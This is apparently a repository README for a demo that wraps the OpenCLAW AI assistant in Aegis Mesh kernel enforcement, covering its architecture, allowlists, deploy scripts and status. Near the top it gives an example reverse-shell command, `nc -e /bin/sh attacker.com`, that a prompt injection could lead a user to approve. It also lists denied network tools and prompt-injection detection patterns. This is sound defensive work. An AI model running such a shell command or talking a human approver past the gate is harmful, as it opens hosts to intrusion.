# OpenCLAW × Aegis Mesh

Wrap [OpenCLAW](https://github.com/openclaw/openclaw) — a 366k-star multi-channel personal AI assistant — with kernel-level governance from [Aegis Mesh](https://aegismesh.dev). Every LLM call, MCP tool dispatch, HTTP egress, and shell exec the assistant tries goes through the same gate that watches the existing fintech / healthcare / insuretech demos.

This folder is the **consumer side** of the integration. It does not build any Aegis component — it pulls them from ECR. The Aegis platform (control-plane, kernel enforcer, sensor, semantic firewall, …) runs once per node; openclaw joins as another agent.

---

## Why wrap OpenCLAW?

OpenCLAW is the most credible bounty / red-team target available right now:

- **MCP-native** — bash tool, fetch tool, filesystem tool already wired in.
- **Multi-channel** — 24+ channels (Slack, Discord, Telegram, …); 24 ways for an attacker to feed it adversarial input.
- **Approval-gated by design** — operators click "approve" on bash commands. Human approval is a great UX but useless against a polished prompt-injection that sounds reasonable.

Aegis sits *under* OpenCLAW's approval gate as a kernel-attested second wall. Even when the user is fooled into clicking approve on `nc -e /bin/sh attacker.com`, the kernel kills the syscall before `main()`. That deny becomes a hash-chained ledger row.

That's the demo punchline.

---

## Architecture

```
┌──────────────────────────────────────────────────────────────┐
│  EC2 host  (Linux, BPF-LSM enabled)                          │
│                                                              │
│   ┌────────────────── compose project: aegis ──────────────┐ │
│   │   postgres   opa   spire-server   spire-agent          │ │
│   │   control-plane   semantic-firewall                    │ │
│   │   aegis-enforcer (kernel BPF-LSM, privileged, pid:host)│ │
│   │   aegis-sensor   (uprobe SSL_read/SSL_write)           │ │
│   └─ already running, owned by aegis-mesh ops ─────────────┘ │
│                                                              │
│   ┌────────────────── compose project: openclaw ────────────┐│
│   │                                                          ││
│   │   openclaw  ←────── wrapped by `aegis run`               ││
│   │   ├─ /usr/local/bin/aegis           (CLI + run wrapper)  ││
│   │   ├─ /usr/local/bin/aegis-proxy     (HTTPS MITM, L7 gate)││
│   │   ├─ /app/openclaw.mjs              (the actual agent)   ││
│   │   ├─ /etc/aegis/bundle/             (AgentCard + 4 rego) ││
│   │   ├─ /root/.openclaw/openclaw.json  (OpenCLAW config)    ││
│   │   └─ /workspace/                    (filesystem MCP root)││
│   └──────────────────────────────────────────────────────────┘│
│                                                              │
└──────────────────────────────────────────────────────────────┘
                            │
                            └──→ user opens http://EC2:18789
                                 (WebChat — only channel enabled)
```

Both compose projects share the network `aegis-full` (172.18.0.0/16) and three UDS volumes (`aegis_aegis-enforcer-admin`, `aegis_aegis-sensor-sock`, `aegis_spire-agent-socket`). The kernel enforcer + sensor see openclaw's PIDs because they run with `pid: host`.

---

## What's gated

The bundle at `bundles/openclaw/` declares OpenCLAW's allowed surface. Anything outside it is denied at the kernel or the capability gate, with a hash-chained ledger row.

| Surface | Allowed | Where it's enforced |
|---|---|---|
| **Tools** | `bash`, `web_search`, `read_file`, `write_file`, `list_directory`, `directory_tree`, `search_files`, `fetch`, `get_current_time`, `convert_time` | Capability gate (proxy L7) — tool name match against `tools_allowed` |
| **HTTP egress** | `generativelanguage.googleapis.com` (Gemini), `github.com` / `raw.githubusercontent.com` / `duckduckgo.com` (fetch MCP) | Capability gate (URL+method); kernel `socket_connect` LSM (DNS proxy → per-PID `allowed_flows` map) |
| **Exec** | `bash`, `sh`, `node`, `npx`, `git`, `curl`, `grep`/`sed`/`awk`/`cat`/`ls`/`jq`, `python3` | Kernel `bprm_check` LSM — `denied_tools` (nmap, nc, ssh, scp, wget, gdb, strace, sudo, …) → BPF `EXEC_DENYLIST` |
| **Prompt content** | Tier-1 patterns: prompt injection, approval bypass, base64-encoded shell, embedded credentials (incl. the exact Gemini key shape `AIza[0-9A-Za-z_-]{35}`) | Proxy REQUEST hook |

`bundles/openclaw/policies/*.rego` is the source of truth — read those for the inline rationale.

---

## Quick start

```bash
# 1. Prereqs
cp .env.example .env
$EDITOR .env                                    # set GEMINI_API_KEY

# 2. Verify the 8 platform images are at the tag we expect in ECR
./scripts/verify-aegis-images.sh                # writes IMAGES.lock.json

# 3. Phase 8 — build the openclaw-aegis image (DEFERRED — review
#    Dockerfile.openclaw + docker-compose.aegis.yml + bundles/ first).
#    When ready, a build-and-push-openclaw.sh script will run on EC2:
#       OPENCLAW_AEGIS_TAG=0.1.0 ./scripts/build-and-push-openclaw.sh

# 4. Deploy
./deploy/deploy.sh                              # 7-step deploy
./deploy/smoke.sh                               # 6-check post-deploy assert
./deploy/tail-ledger.sh                         # live ledger tail

# Open http://${EC2_HOST}:18789 — that's WebChat.
```

---

## What's where

```
openclaw/
├── README.md                       this file
├── Dockerfile.openclaw             Phase 7 — wrap recipe (Phase 8 builds it)
├── docker-compose.aegis.yml        agent overlay; joins existing platform
├── .env.example                    config template
├── .env                            real values (gitignored)
├── .gitignore
├── IMAGES.lock.json                output of verify-aegis-images.sh
│
├── bundles/openclaw/               the agent's permission declaration
│   ├── aegis-agent.yaml            ← AgentCard (tools, endpoints, exec, DNS)
│   └── policies/
│       ├── tool_allowlist.rego     gate MCP tool calls by name
│       ├── endpoint_allowlist.rego gate HTTP egress by host+method+path
│       ├── exec_allowlist.rego     bprm_check kernel exec gate
│       └── semantic_firewall.rego  Tier-1 prompt-injection patterns
│
├── config/
│   └── openclaw.json               OpenCLAW config: WebChat-only, Gemini,
│                                   3 MCPs, bash gated, update check off
│
├── scripts/                        consumer-side helpers
│   ├── _lib.sh                     shared bash helpers
│   ├── ecr-login.sh                docker login → ECR (Mac + EC2)
│   └── verify-aegis-images.sh      assert ECR has 8 required images
│
└── deploy/                         deploy lifecycle
    ├── deploy.sh                   pre-flight + sync + up + bundle apply
    ├── teardown.sh                 compose down (--purge to drop volume)
    ├── smoke.sh                    6 assertions (health → kernel deny)
    └── tail-ledger.sh              stream openclaw_demo ledger rows
```

---

## ECR images

| Image | Source | Used by |
|---|---|---|
| `aegismesh/control-plane:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/runner:0.6.0` | aegis-mesh repo | extracted in Dockerfile.openclaw |
| `aegismesh/aegis-enforcer:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/aegis-sensor:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/spire-server:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/spire-agent:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/opa:0.6.0` | aegis-mesh repo | platform |
| `aegismesh/semantic-firewall:0.6.0` | aegis-mesh repo | platform |
| **`openclaw/openclaw-aegis:0.1.0`** | this folder (Phase 8) | the agent overlay |

The 8 platform images are built + pushed by the aegis-mesh team. We verify they exist (`verify-aegis-images.sh`), capture digests for reproducibility (`IMAGES.lock.json`), and pull them at compose-up time. We never build them here.

---

## Status

| Phase | Status |
|---|---|
| 1. Inventory + ECR auth + version-tag confirm | ✓ |
| 2a. `scripts/_lib.sh` + `ecr-login.sh` + `verify-aegis-images.sh` | ✓ |
| 2b. Rebuild + push 8 platform images at `:0.6.0` | ✓ |
| 3. Bundle: AgentCard + 4 rego policies | ✓ |
| 4. OpenCLAW config (`openclaw.json` + `.env` wiring) | ✓ |
| 5. `docker-compose.aegis.yml` (agent overlay) | ✓ |
| 6. Deploy lifecycle scripts | ✓ |
| 7. **README + `Dockerfile.openclaw` skeleton** | ✓ — review-only |
| 8. Build + push `openclaw/openclaw-aegis:0.1.0` to ECR | deferred |

Phase 8 is gated on your review of phases 3, 5, 7. Once approved, a `scripts/build-and-push-openclaw.sh` script will:
1. SSH to EC2 (Linux build host — same kernel-arch as deploy target)
2. Clone or update the openclaw upstream source there
3. `docker build -f Dockerfile.openclaw -t openclaw/openclaw-aegis:${OPENCLAW_AEGIS_TAG}` against that build context
4. ECR login + tag + push
5. Re-run `verify-aegis-images.sh` to confirm the digest

---

## Troubleshooting

**`deploy.sh` fails at step 1 with "openclaw-aegis not found in ECR"**
→ Phase 8 hasn't run. Build + push the wrap image before deploying.

**`deploy.sh` fails at step 1 with "platform compose project 'aegis' is not running"**
→ The aegis platform is owned by aegis-mesh ops, not this folder. SSH to EC2 and bring it up via the aegis-mesh tools (or have whoever runs that side bring it up first).

**Container is up but `docker exec openclaw aegis bundle apply` returns "agent already registered"**
→ Idempotent on success — that means a prior deploy left the registration in place. Either run `./deploy/teardown.sh` first, or accept the existing registration (no behavioural difference).

**WebChat at `:18789` returns 403**
→ The OpenCLAW config sets `gateway.auth.mode: "none"` for the demo. If 403 happens, confirm `config/openclaw.json` is synced to `${REMOTE_DIR}/config/openclaw.json` and the container restarted (`./deploy/teardown.sh && ./deploy/deploy.sh`).

**Smoke test "kernel exec gate" check is `nmap not present`**
→ Expected. The image deliberately doesn't ship nmap; the test still proves the binary set is tight. To prove the kernel deny *positively*, install nmap inside the container at runtime (`docker exec -u 0 openclaw apt-get install -y nmap`) and re-run smoke.

---

## Demo posture

This bundle is **deliberately permissive**. It allows real Gemini, real MCP filesystem ops, real `fetch` HTTP GETs against GitHub/DuckDuckGo, and real bash. The fun is watching the kernel hold the line on everything else: nmap exec, raw IP socket connects to non-allowlisted CIDRs, base64-encoded shell payloads, embedded API keys in LLM prompts.

For a real production deploy of OpenCLAW, you'd narrow:
- Drop `bash` from `tools_allowed`
- Replace `https://github.com/*` wildcard with specific hosts
- Set `gateway.auth.mode` to `"trusted-proxy"` or `"token"`
- Bake an opinionated MCP set (drop `fetch`; add memory + a curated github MCP with restricted scopes)

The bundle layout is the same — only the lists narrow.

---

## License

MIT. OpenCLAW is MIT (upstream). Aegis Mesh policies are MIT-equivalent.
